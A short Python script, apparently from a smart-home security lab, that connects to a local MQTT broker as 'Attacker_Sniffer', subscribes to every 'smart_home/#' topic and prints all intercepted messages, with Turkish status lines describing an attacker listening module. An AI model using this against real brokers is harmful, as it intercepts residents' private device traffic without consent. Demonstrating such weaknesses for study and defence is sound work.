import paho.mqtt.client as mqtt

def on_connect(client, userdata, flags, rc):
    print(f"Sniffer bağlandı, kod: {rc}")
    client.subscribe("smart_home/#")

def on_message(client, userdata, msg):
    print(f"[SNIFF] Konu: {msg.topic} | Veri: {msg.payload.decode()}")

client = mqtt.Client("Attacker_Sniffer")
client.on_connect = on_connect
client.on_message = on_message

client.connect("localhost", 1883, 60)
print("Saldırgan dinleme modülü aktif, trafik izleniyor...")
client.loop_forever()